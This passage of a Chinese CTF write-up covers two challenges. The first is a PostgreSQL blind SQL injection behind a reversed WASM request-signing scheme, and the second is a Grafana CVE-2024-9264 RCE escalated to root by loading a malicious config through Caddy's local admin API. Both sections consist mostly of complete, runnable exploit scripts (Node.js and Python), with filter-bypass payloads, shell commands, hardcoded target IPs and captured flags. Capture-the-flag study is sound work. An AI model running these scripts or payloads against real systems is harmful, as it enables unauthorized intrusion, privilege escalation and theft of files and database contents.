    const out = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
    return out;
  }

  function bytesToB64Url(bytes) {
    let bin = "";
    for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  }

  function rotl32(x, r) {
    return ((x << r) | (x >>> (32 - r))) >>> 0;
  }

  function rotr32(x, r) {
    return ((x >>> r) | (x << (32 - r))) >>> 0;
  }

  const rotScr = [1, 5, 9, 13, 17, 3, 11, 19];

  function maskBytes(nonceB64, ts) {
    const nb = b64UrlToBytes(nonceB64);
    let s = 0 >>> 0;
    for (let i = 0; i < nb.length; i++) {
      s = (Math.imul(s, 131) + nb[i]) >>> 0;
    }
    const hi = Math.floor(ts / 0x100000000);
    s = (s ^ (ts >>> 0) ^ (hi >>> 0)) >>> 0;
    const out = new Uint8Array(32);
    for (let i = 0; i < 32; i++) {
      s ^= (s << 13) >>> 0;
      s ^= s >>> 17;
      s ^= (s << 5) >>> 0;
      out[i] = s & 0xff;
    }
    return out;
  }

  function unscramble(pre, nonceB64, ts) {
    const buf = b64UrlToBytes(pre);
    if (buf.length !== 32) throw new Error("prep");
    for (let i = 0; i < 8; i++) {
      const o = i * 4;
      let w =
        (buf[o] | (buf[o + 1] << 8) | (buf[o + 2] << 16) | (buf[o + 3] << 24)) >>> 0;
      w = rotr32(w, rotScr[i]);
      buf[o] = w & 0xff;
      buf[o + 1] = (w >>> 8) & 0xff;
      buf[o + 2] = (w >>> 16) & 0xff;
      buf[o + 3] = (w >>> 24) & 0xff;
    }
    const mask = maskBytes(nonceB64, ts);
    for (let i = 0; i < 32; i++) buf[i] ^= mask[i];
    return buf;
  }

  function probeMask(probe, ts) {
    let s = 0 >>> 0;
    for (let i = 0; i < probe.length; i++) {
      s = (Math.imul(s, 33) + probe.charCodeAt(i)) >>> 0;
    }
    const hi = Math.floor(ts / 0x100000000);
    s = (s ^ (ts >>> 0) ^ (hi >>> 0)) >>> 0;
    const out = new Uint8Array(32);
    for (let i = 0; i < 32; i++) {
      s = (Math.imul(s, 1103515245) + 12345) >>> 0;
      out[i] = (s >>> 16) & 0xff;
    }
    return out;
  }

  function mixSecret(buf, probe, ts) {
    const mask = probeMask(probe, ts);
    if (mask[0] & 1) {
      for (let i = 0; i < 32; i += 2) {
        const t = buf[i];
        buf[i] = buf[i + 1];
        buf[i + 1] = t;
      }
    }
    if (mask[1] & 2) {
      for (let i = 0; i < 8; i++) {
        const o = i * 4;
        let w =
          (buf[o] | (buf[o + 1] << 8) | (buf[o + 2] << 16) | (buf[o + 3] << 24)) >>> 0;
        w = rotl32(w, 3);
        buf[o] = w & 0xff;
        buf[o + 1] = (w >>> 8) & 0xff;
        buf[o + 2] = (w >>> 16) & 0xff;
        buf[o + 3] = (w >>> 24) & 0xff;
      }
    }
    for (let i = 0; i < 32; i++) buf[i] ^= mask[i];
    return buf;
  }

  async function loadWasm() {
    if (wasmReady) return wasmReady;
    wasmReady = (async () => {
      const go1 = new Go();
      const resp1 = await fetch("/static/" + _d(5));
      const buf1 = await resp1.arrayBuffer();
      const { instance: inst1 } = await WebAssembly.instantiate(buf1, go1.importObject);
      go1.run(inst1);

      const go2 = new Go();
      const resp2 = await fetch("/static/" + _d(6));
      const buf2 = await resp2.arrayBuffer();
      const { instance: inst2 } = await WebAssembly.instantiate(buf2, go2.importObject);
      go2.run(inst2);

      for (let i = 0; i < 100; i++) {
        if (typeof globalThis.__suPrep === "function" && typeof globalThis.__suFinish === "function") return true;
        await new Promise((r) => setTimeout(r, 10));
      }
      throw new Error("wasm init");
    })();
    return wasmReady;
  }

  async function getSignMaterial() {
    const res = await fetch(_d(0), { method: "GET" });
    const data = await res.json();
    if (!data.ok) throw new Error(data.error || "sign");
    return data.data;
  }

  async function doQuery() {
    err.textContent = "";
    out.textContent = "";
    const q = $("q").value || "";
    if (!q) {
      err.textContent = "empty";
      return;
    }
    try {
      await loadWasm();
      const material = await getSignMaterial();
      const ua = navigator.userAgent || "";
      const uaData = navigator.userAgentData;
      const brands = uaData && uaData.brands ? uaData.brands.map((b) => b.brand + ":" + b.version).join(",") : "";
      const tz = (() => {
        try {
          return Intl.DateTimeFormat().resolvedOptions().timeZone || "";
        } catch {
          return "";
        }
      })();
      const intl = (() => {
        try {
          return Intl.DateTimeFormat().resolvedOptions().locale ? "1" : "0";
        } catch {
          return "0";
        }
      })();
      const wd = navigator.webdriver ? "1" : "0";
      const probe = "wd=" + wd + ";tz=" + tz + ";b=" + brands + ";intl=" + intl;

      const pre = globalThis.__suPrep(
        _d(2),
        _d(1),
        q,
        material.nonce,
        String(material.ts),
        material.seed,
        material.salt,
        ua,
        probe
      );
      if (!pre) throw new Error("prep");
      const secret2 = unscramble(pre, material.nonce, material.ts);
      const mixed = mixSecret(secret2, probe, material.ts);
      const sig = globalThis.__suFinish(
        _d(2),
        _d(1),
        q,
        material.nonce,
        String(material.ts),
        bytesToB64Url(mixed),
        probe
      );

      const res = await fetch(_d(1), {
        method: _d(2),
        headers: { [_d(3)]: _d(4) },
        body: JSON.stringify({ q, nonce: material.nonce, ts: material.ts, sign: sig })
      });
      const data = await res.json();
      if (!data.ok) {
        err.textContent = data.error || "error";
        return;
      }
      out.textContent = JSON.stringify(data.data, null, 2);
    } catch (e) {
      err.textContent = String(e.message || e);
    }
  }

  window.addEventListener("DOMContentLoaded", () => {
    $("run").addEventListener("click", doQuery);
    $("q").addEventListener("keydown", (e) => {
      if (e.key === "Enter") doQuery();
    });
  });
})();
```

前端不会直接把 `q` 发送到 `/api/query`，而是先调用 `/api/sign` 获取 `nonce/ts/seed/salt`，然后调用 `wasm` 暴露的两个函数:

- `__suPrep(...)`
- `__suFinish(...)`

中间还会进行两段 JS 混淆处理:

1. `unscramble(pre, nonce, ts)`
2. `mixSecret(secret2, probe, ts)`

最终得到 `sign`，请求体为:

```json
{
	"q": "...",
	"nonce": "...",
	"ts": 123456789,
	"sign": "..."
}
```

所以，第一步不是直接注入，而是先**完整复现签名链**，让服务端接受我们构造的 **SQL payload**

用复现签名后的请求测试单引号:

- 输入: `'`
- 返回: `ERROR: unterminated quoted string ... (SQLSTATE 42601)`

可确定: 存在 **SQL 注入**；数据库是 `PostgreSQL`；输入在字符串上下文中
同时观察到有关键字拦截（返回 `blocked`），常见的 `UNION / OR / AND / -- / /* / ;` 会被过滤

虽然被过滤了常规拼接方式，但仍可利用字符串拼接表达式:

```sql
%'||(SELECT ... )||'
```

其核心是把原有 `LIKE '%{q}%'`中的字符串闭合后，拼接一个子查询表达式，再补回字符串

为了避免 `OR/AND` 关键字，我们使用:

```sql
CASE WHEN (条件) THEN '%' ELSE 'NO_MATCH' END
```

这样查询是否返回记录数量（有数据 / 无数据）就能作为布尔信号，形成盲注通道

布尔探测 payload 模板:

```sql
%'||(SELECT CASE WHEN (<cond>) THEN '%' ELSE 'NO_MATCH_9QX' END)||'
```

判断规则:

- 返回 `data` 非空 -> 条件为真
- 返回 `data` 为空 -> 条件为假

随后通过二分法逐字符读取:

1. 先判断长度是否覆盖当前位置
2. 用 `ascii(substring(...)) >= mid` 做二分
3. 还原字符串

枚举目标为:

- `pg_class` + `pg_namespace` 枚举 `public` 下普通表
- 对每个表用 `row_to_json` 读取首行内容

最终表有:

- `posts`
- `secrets`

从 `secrets` 首行拿到:
`{"id":1,"flag":"SUCTF{P9s9L_!Nject!On_IS_3@$Y_RiGht}"}`

```javascript
const fs = require("fs");
const path = require("path");

const target = process.argv[2] || "http://101.245.108.250:10001";

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36";

function b64UrlToBytes(s) {
    let t = s.replace(/-/g, "+").replace(/_/g, "/");
    while (t.length % 4) t += "=";
    return new Uint8Array(Buffer.from(t, "base64"));
}

function bytesToB64Url(bytes) {
    return Buffer.from(bytes)
        .toString("base64")
        .replace(/\+/g, "-")
        .replace(/\//g, "_")
        .replace(/=+$/, "");
}

function rotl32(x, r) {
    return ((x << r) | (x >>> (32 - r))) >>> 0;
}

function rotr32(x, r) {
    return ((x >>> r) | (x << (32 - r))) >>> 0;
}

const rotScr = [1, 5, 9, 13, 17, 3, 11, 19];

function maskBytes(nonceB64, ts) {
    const nb = b64UrlToBytes(nonceB64);
    let s = 0 >>> 0;
    for (let i = 0; i < nb.length; i++) {
        s = (Math.imul(s, 131) + nb[i]) >>> 0;
    }
    const hi = Math.floor(ts / 0x100000000);
    s = (s ^ (ts >>> 0) ^ (hi >>> 0)) >>> 0;
    const out = new Uint8Array(32);
    for (let i = 0; i < 32; i++) {
        s ^= (s << 13) >>> 0;
        s ^= s >>> 17;
        s ^= (s << 5) >>> 0;
        out[i] = s & 0xff;
    }
    return out;
}

function unscramble(pre, nonceB64, ts) {
    const buf = b64UrlToBytes(pre);
    if (buf.length !== 32) throw new Error("prep");
    for (let i = 0; i < 8; i++) {
        const o = i * 4;
        let w =
            (buf[o] | (buf[o + 1] << 8) | (buf[o + 2] << 16) | (buf[o + 3] << 24)) >>> 0;
        w = rotr32(w, rotScr[i]);
        buf[o] = w & 0xff;
        buf[o + 1] = (w >>> 8) & 0xff;
        buf[o + 2] = (w >>> 16) & 0xff;
        buf[o + 3] = (w >>> 24) & 0xff;
    }
    const mask = maskBytes(nonceB64, ts);
    for (let i = 0; i < 32; i++) buf[i] ^= mask[i];
    return buf;
}

function probeMask(probe, ts) {
    let s = 0 >>> 0;
    for (let i = 0; i < probe.length; i++) {
        s = (Math.imul(s, 33) + probe.charCodeAt(i)) >>> 0;
    }
    const hi = Math.floor(ts / 0x100000000);
    s = (s ^ (ts >>> 0) ^ (hi >>> 0)) >>> 0;
    const out = new Uint8Array(32);
    for (let i = 0; i < 32; i++) {
        s = (Math.imul(s, 1103515245) + 12345) >>> 0;
        out[i] = (s >>> 16) & 0xff;
    }
    return out;
}

function mixSecret(buf, probe, ts) {
    const mask = probeMask(probe, ts);
    if (mask[0] & 1) {
        for (let i = 0; i < 32; i += 2) {
            const t = buf[i];
            buf[i] = buf[i + 1];
            buf[i + 1] = t;
        }
    }
    if (mask[1] & 2) {
        for (let i = 0; i < 8; i++) {
            const o = i * 4;
            let w =
                (buf[o] | (buf[o + 1] << 8) | (buf[o + 2] << 16) | (buf[o + 3] << 24)) >>> 0;
            w = rotl32(w, 3);
            buf[o] = w & 0xff;
            buf[o + 1] = (w >>> 8) & 0xff;
            buf[o + 2] = (w >>> 16) & 0xff;
            buf[o + 3] = (w >>> 24) & 0xff;
        }
    }
    for (let i = 0; i < 32; i++) buf[i] ^= mask[i];
    return buf;
}

async function loadWasm() {
    require("./wasm_exec.js");

    const go1 = new globalThis.Go();
    const mod1 = await WebAssembly.instantiate(fs.readFileSync(path.join(__dirname, "crypto1.wasm")), go1.importObject);
    go1.run(mod1.instance);

    const go2 = new globalThis.Go();
    const mod2 = await WebAssembly.instantiate(fs.readFileSync(path.join(__dirname, "crypto2.wasm")), go2.importObject);
    go2.run(mod2.instance);

    for (let i = 0; i < 200; i++) {
        if (typeof globalThis.__suPrep === "function" && typeof globalThis.__suFinish === "function") {
            return;
        }
        await new Promise((r) => setTimeout(r, 10));
    }
    throw new Error("wasm init failed");
}

async function signedQuery(q) {
    const signRes = await fetch(`${target}/api/sign`, {
        headers: { "user-agent": UA }
    });
    const signData = await signRes.json();
    if (!signData.ok) throw new Error(`sign failed: ${JSON.stringify(signData)}`);
    const material = signData.data;

    const probe = "wd=0;tz=Asia/Shanghai;b=Chromium:137,Not=A?Brand:24,Google Chrome:137;intl=1";

    const pre = globalThis.__suPrep(
        "POST",
        "/api/query",
        q,
        material.nonce,
        String(material.ts),
        material.seed,
        material.salt,
        UA,
        probe
    );
    if (!pre) throw new Error("prep failed");

    const secret2 = unscramble(pre, material.nonce, material.ts);
    const mixed = mixSecret(secret2, probe, material.ts);
    const sig = globalThis.__suFinish(
        "POST",
        "/api/query",
        q,
        material.nonce,
        String(material.ts),
        bytesToB64Url(mixed),
        probe
    );

    const res = await fetch(`${target}/api/query`, {
        method: "POST",
        headers: {
            "content-type": "application/json",
            "user-agent": UA
        },
        body: JSON.stringify({ q, nonce: material.nonce, ts: material.ts, sign: sig })
    });
    return res.json();
}

function makePayload(condSql) {
    return `%'||(SELECT CASE WHEN (${condSql}) THEN '%' ELSE 'NO_MATCH_9QX' END)||'`;
}

async function askBool(condSql) {
    const q = makePayload(condSql);
    const r = await signedQuery(q);
    if (!r.ok) {
        throw new Error(`query failed: ${JSON.stringify(r)}`);
    }
    return Array.isArray(r.data) && r.data.length > 0;
}

async function findAscii(exprSql, pos) {
    const hasPos = await askBool(`(SELECT length(${exprSql}))>=${pos}`);
    if (!hasPos) return 0;

    let lo = 32;
    let hi = 126;
    while (lo < hi) {
        const mid = Math.floor((lo + hi + 1) / 2);
        const cond = `(SELECT ascii(substring(${exprSql} from ${pos} for 1)))>=${mid}`;
        const ok = await askBool(cond);
        if (ok) {
            lo = mid;
        } else {
            hi = mid - 1;
        }
        await new Promise((r) => setTimeout(r, 80));
    }
    return lo;
}

async function readString(exprSql, maxLen = 80) {
    let out = "";
    for (let i = 1; i <= maxLen; i++) {
        const c = await findAscii(exprSql, i);
        if (!c) break;
        out += String.fromCharCode(c);
        process.stdout.write(`\r${out}`);
    }
    process.stdout.write("\n");
    return out;
}

async function tableAt(idx) {
    const expr = `(SELECT c.relname FROM pg_class c JOIN pg_namespace n ON c.relnamespace=n.oid WHERE concat(c.relkind,n.nspname)='rpublic' OFFSET ${idx} LIMIT 1)`;
    const exists = await askBool(`(SELECT length(${expr}))>0`);
    if (!exists) return null;
    return readString(expr, 40);
}

async function dumpRowJson(table, rowIdx) {
    const expr = `(SELECT concat((SELECT row_to_json(t) FROM ${table} t OFFSET ${rowIdx} LIMIT 1)))`;
    const exists = await askBool(`(SELECT length(${expr}))>0`);
    if (!exists) return null;
    return readString(expr, 180);
}

(async () => {
    console.log(`[+] target: ${target}`);
    await loadWasm();

    const tables = [];
    for (let i = 0; i < 8; i++) {
        process.stdout.write(`[+] enum table ${i} ... `);
        const t = await tableAt(i);
        if (!t) {
            console.log("none");
            break;
        }
        tables.push(t);
        console.log(`=> ${t}`);
    }

    for (const t of tables) {
        console.log(`\n[+] dump first rows from ${t}`);
        for (let r = 0; r < 3; r++) {
            process.stdout.write(`  row ${r}: `);
            const j = await dumpRowJson(t, r);
            if (!j) {
                console.log("<none>");
                break;
            }
            console.log(`=> ${j}`);
            if (/flag\{|suctf\{|ctf\{/i.test(j)) {
                console.log(`\nflag: ${j}`);
                return;
            }
        }
    }
})().catch((e) => {
    console.error(e);
    process.exit(1);
});
```

## SU_Thief

> The lazy admin neglected that the closest thief around him could help him steal /root/flag

可以发现是 **Grafana 11.0.0**，尝试默认账密没有进去，然后爆了一手是`admin/1q2w3e`，结合版本可以搜到 `CVE-2024-9264`

虽然 `CVE-2024-9264` 能 RCE，但执行身份是 `grafana`，权限不足以读取 `/root/flag`

所以这题的重点不是“直接打 RCE 读 root”，而是题目提示里的`closest thief around him could help him steal`

枚举进程后发现：

- `caddy` 以 `root` 身份运行
- 本地可访问 Caddy admin API：`127.0.0.1:2019`

也就是：

1. 我们先用 Grafana RCE（grafana 权限）
2. 再从内网访问 Caddy admin API（root 服务）
3. 热加载一个恶意 Caddy 配置，让它把 `/` 当静态目录暴露到一个新路由
4. 最后从外部 HTTP 直接读 `/root/flag`

```py
import argparse
import base64
import json
import re
import sys
from typing import Any, Dict

import requests

class ExploitError(Exception):
    pass

class SUThiefExploit:
    def __init__(self, base_url: str, username: str, password: str, timeout: int = 15):
        self.base_url = base_url.rstrip("/")
        self.auth = (username, password)
        self.timeout = timeout
        self.session = requests.Session()

    def _ds_query(self, expression: str) -> Dict[str, Any]:
        url = (
            f"{self.base_url}/api/ds/query"
            "?ds_type=__expr__&expression=true&requestId=Q101"
        )
        payload = {
            "queries": [
                {
                    "refId": "B",
                    "datasource": {
                        "type": "__expr__",
                        "uid": "__expr__",
                        "name": "Expression",
                    },
                    "type": "sql",
                    "hide": False,
                    "expression": expression,
                    "window": "",
                }
            ],
            "from": "1729313027261",
            "to": "1729334627261",
        }

        resp = self.session.post(
            url,
            auth=self.auth,
            json=payload,
            timeout=self.timeout,
        )
        if resp.status_code != 200:
            raise ExploitError(
                f"/api/ds/query HTTP {resp.status_code}: {resp.text[:300]}")

        try:
            data = resp.json()
        except Exception as exc:
            raise ExploitError(
                f"/api/ds/query returned non-JSON: {resp.text[:300]}") from exc

        return data

    @staticmethod
    def _extract_content(data: Dict[str, Any]) -> str:
        try:
            values = data["results"]["B"]["frames"][0]["data"]["values"]
            content = values[0][0]
            if not isinstance(content, str):
                return str(content)
            try:
                return content.encode("utf-8").decode("unicode_escape").encode("latin1", errors="ignore").decode("utf-8", errors="ignore")
            except Exception:
                return content
        except Exception:
            err = data.get("results", {}).get("B", {}).get("error")
            if err:
                raise ExploitError(f"query failed: {err}")
            raise ExploitError(
                f"unexpected ds/query response: {json.dumps(data)[:600]}")

    def read_file(self, path: str) -> str:
        safe_path = path.replace("'", "''")
        expr = f"SELECT content FROM read_blob('{safe_path}')"
        data = self._ds_query(expr)
        return self._extract_content(data)

    def run_shell(self, command: str) -> str:
        # SQL string uses single quotes, so escape any single quote in shell command.
        cmd = command.replace("'", "''")
        expr = (
            "SELECT 1;"
            "install shellfs from community;"
            "LOAD shellfs;"
            f"SELECT * FROM read_csv('{cmd} >/tmp/grafana_cmd_output 2>&1 |')"
        )

        _ = self._ds_query(expr)
        return self.read_file("/tmp/grafana_cmd_output")

    def get_health(self) -> Dict[str, Any]:
        url = f"{self.base_url}/api/health"
        resp = self.session.get(url, timeout=self.timeout)
        if resp.status_code != 200:
            raise ExploitError(f"/api/health HTTP {resp.status_code}")
        return resp.json()

    def load_caddy_steal_route(self) -> str:
        cfg_obj = {
            "admin": {"listen": "127.0.0.1:2019"},
            "apps": {
                "http": {
                    "servers": {
                        "srv0": {
                            "listen": [":80"],
                            "routes": [
                                {
                                    "match": [{"path": ["/steal/*"]}],
                                    "handle": [
                                        {
                                            "handler": "subroute",
                                            "routes": [
                                                {
                                                    "handle": [
                                                        {
                                                            "handler": "rewrite",
                                                            "strip_path_prefix": "/steal",
                                                        }
                                                    ]
                                                },
                                                {
                                                    "handle": [
                                                        {"handler": "vars",
                                                            "root": "/"},
                                                        {
                                                            "handler": "file_server",
                                                            "hide": ["/tmp/Caddyfile"],
                                                        },
                                                    ]
                                                },
                                            ],
                                        }
                                    ],
                                },
                                {
                                    "handle": [
                                        {
                                            "handler": "reverse_proxy",
                                            "upstreams": [{"dial": "127.0.0.1:3000"}],
                                        }
                                    ]
                                },
                            ],
                        }
                    }
                }
            },
        }

        cfg_json = json.dumps(cfg_obj, separators=(",", ":"))
        cfg_b64 = base64.b64encode(cfg_json.encode()).decode()

        cmd = (
            f"echo {cfg_b64} | base64 -d >/tmp/caddy_steal.json; "
            'curl -s -X POST -H "Content-Type: application/json" '
            "--data-binary @/tmp/caddy_steal.json http://127.0.0.1:2019/load"
        )
        return self.run_shell(cmd)

    def verify_steal_route(self) -> bool:
        out = self.run_shell("curl -s http://127.0.0.1:2019/config/")
        return "/steal/*" in out

    def fetch_flag_via_steal(self) -> str:
        url = f"{self.base_url}/steal/root/flag"
        resp = self.session.get(url, timeout=self.timeout)
        if resp.status_code != 200:
            raise ExploitError(
                f"GET /steal/root/flag HTTP {resp.status_code}: {resp.text[:300]}")
        return resp.text.strip()

def main() -> int:
    parser = argparse.ArgumentParser(description="SU_Thief one-click exploit")
    parser.add_argument(
        "--url", default="http://156.239.26.40:13333", help="Target base URL")
    parser.add_argument("--user", default="admin", help="Grafana username")
    parser.add_argument("--password", default="1q2w3e",
                        help="Grafana password")
    parser.add_argument("--timeout", type=int, default=15, help="HTTP timeout")
    args = parser.parse_args()

    exp = SUThiefExploit(args.url, args.user, args.password, args.timeout)

    try:
        print("[+] Checking target health...")
        health = exp.get_health()
        print(f"[+] Grafana version: {health.get('version')}")

        print("[+] Verifying RCE context with id...")
        id_out = exp.run_shell("id")
        print(id_out.strip())

        print("[+] Loading malicious Caddy route via local admin API...")
        route_ok = False
        for i in range(1, 4):
            load_out = exp.load_caddy_steal_route().strip()
            if load_out:
                print(f"[i] /load attempt {i} output: {load_out}")
            else:
                print(f"[+] /load attempt {i} output empty (usually success).")

            route_ok = exp.verify_steal_route()
            if route_ok:
                print("[+] Verified /steal route is active in Caddy config.")
                break
            print("[!] /steal route not active yet, retrying...")

        if not route_ok:
            raise ExploitError("failed to activate /steal route after retries")

        print("[+] Fetching /root/flag through /steal route...")
        flag = exp.fetch_flag_via_steal()
        print(f"\n[FLAG] {flag}")

        if "<title>Grafana</title>" in flag:
            raise ExploitError(
                "received Grafana HTML instead of flag; /steal route may not be taking effect")

        m = re.search(r"SUCTF\{[^\n\r}]+\}", flag)
        if m:
            print(f"[+] Parsed flag: {m.group(0)}")
        return 0

    except ExploitError as exc:
        print(f"[-] Exploit failed: {exc}")
        return 1
    except requests.RequestException as exc:
        print(f"[-] Network error: {exc}")
        return 1

if __name__ == "__main__":
    sys.exit(main())
# SUCTF{c4ddy_4dm1n_4p1_2019_pr1v35c}
```
